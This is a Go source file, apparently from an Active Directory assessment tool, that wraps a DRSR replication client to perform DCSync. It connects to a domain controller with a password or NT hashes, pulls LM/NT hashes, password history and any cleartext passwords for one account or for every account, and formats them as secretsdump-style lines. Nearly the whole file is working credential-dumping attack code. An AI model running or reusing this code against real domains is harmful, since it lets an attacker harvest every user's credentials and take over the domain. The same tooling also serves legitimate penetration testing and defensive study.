package rpc

import (
	"encoding/hex"
	"fmt"

	msdrsr "github.com/TheManticoreProject/Manticore/network/dcerpc/ms-protocols/ms-drsr"
	"github.com/TheManticoreProject/Manticore/windows/credentials"
)

// DCSyncAccountSecrets is an ADIOE-owned view of one replicated account.
type DCSyncAccountSecrets struct {
	DN                string   `json:"dn,omitempty"`
	SAMAccountName    string   `json:"sam_account_name"`
	RID               uint32   `json:"rid"`
	LMHash            string   `json:"lm_hash,omitempty"`
	NTHash            string   `json:"nt_hash,omitempty"`
	HasLM             bool     `json:"has_lm"`
	HasNT             bool     `json:"has_nt"`
	IsDeleted         bool     `json:"is_deleted,omitempty"`
	LMHistory         []string `json:"lm_history,omitempty"`
	NTHistory         []string `json:"nt_history,omitempty"`
	CleartextPassword string   `json:"cleartext_password,omitempty"`
}

// SecretsdumpLine renders the account as "name:rid:lm:nt:::".
func (a DCSyncAccountSecrets) SecretsdumpLine() string {
	return fmt.Sprintf("%s:%d:%s:%s:::", a.SAMAccountName, a.RID, a.LMHash, a.NTHash)
}

// DCSyncOptions configures a DCSync operation.
type DCSyncOptions struct {
	Host     string
	Domain   string
	User     string
	Password string
	Hashes   string
}

func convertSecrets(s *msdrsr.AccountSecrets) DCSyncAccountSecrets {
	if s == nil {
		return DCSyncAccountSecrets{}
	}
	out := DCSyncAccountSecrets{
		DN: s.DN, SAMAccountName: s.SAMAccountName, RID: s.RID,
		HasLM: s.HasLM, HasNT: s.HasNT, IsDeleted: s.IsDeleted,
		CleartextPassword: s.CleartextPassword,
	}
	if s.HasLM {
		out.LMHash = hex.EncodeToString(s.LMHash[:])
	}
	if s.HasNT {
		out.NTHash = hex.EncodeToString(s.NTHash[:])
	}
	for _, h := range s.LMHistory {
		out.LMHistory = append(out.LMHistory, hex.EncodeToString(h[:]))
	}
	for _, h := range s.NTHistory {
		out.NTHistory = append(out.NTHistory, hex.EncodeToString(h[:]))
	}
	return out
}

func newDRSR(opts DCSyncOptions) (*msdrsr.Client, error) {
	if opts.Host == "" {
		return nil, fmt.Errorf("rpc: host is required")
	}
	creds, err := credentials.NewCredentials(opts.Domain, opts.User, opts.Password, opts.Hashes)
	if err != nil {
		return nil, fmt.Errorf("rpc: credentials: %w", err)
	}
	c := msdrsr.New(opts.Host, creds)
	if err := c.Connect(); err != nil {
		_ = c.Close()
		return nil, fmt.Errorf("rpc: drsuapi connect: %w", err)
	}
	return c, nil
}

// DCSyncByDN replicates one account identified by distinguished name.
func DCSyncByDN(opts DCSyncOptions, dn string) (DCSyncAccountSecrets, error) {
	c, err := newDRSR(opts)
	if err != nil {
		return DCSyncAccountSecrets{}, err
	}
	defer c.Close()
	sec, err := c.DCSyncByDN(dn)
	if err != nil {
		return DCSyncAccountSecrets{}, fmt.Errorf("rpc: DCSyncByDN: %w", err)
	}
	return convertSecrets(sec), nil
}

// DCSyncByAccount replicates one account identified by NT4 name (DOMAIN\user).
func DCSyncByAccount(opts DCSyncOptions, account string) (DCSyncAccountSecrets, error) {
	c, err := newDRSR(opts)
	if err != nil {
		return DCSyncAccountSecrets{}, err
	}
	defer c.Close()
	sec, err := c.DCSyncByAccount(account)
	if err != nil {
		return DCSyncAccountSecrets{}, fmt.Errorf("rpc: DCSyncByAccount: %w", err)
	}
	return convertSecrets(sec), nil
}

// DCSyncByUPN replicates one account identified by userPrincipalName.
func DCSyncByUPN(opts DCSyncOptions, upn string) (DCSyncAccountSecrets, error) {
	c, err := newDRSR(opts)
	if err != nil {
		return DCSyncAccountSecrets{}, err
	}
	defer c.Close()
	sec, err := c.DCSyncByUPN(upn)
	if err != nil {
		return DCSyncAccountSecrets{}, fmt.Errorf("rpc: DCSyncByUPN: %w", err)
	}
	return convertSecrets(sec), nil
}

// DCSyncAll replicates the naming context and returns secrets for every account.
func DCSyncAll(opts DCSyncOptions, ncDN string) ([]DCSyncAccountSecrets, error) {
	c, err := newDRSR(opts)
	if err != nil {
		return nil, err
	}
	defer c.Close()
	all, err := c.DCSyncAll(ncDN)
	if err != nil {
		return nil, fmt.Errorf("rpc: DCSyncAll: %w", err)
	}
	out := make([]DCSyncAccountSecrets, 0, len(all))
	for _, sec := range all {
		out = append(out, convertSecrets(sec))
	}
	return out, nil
}
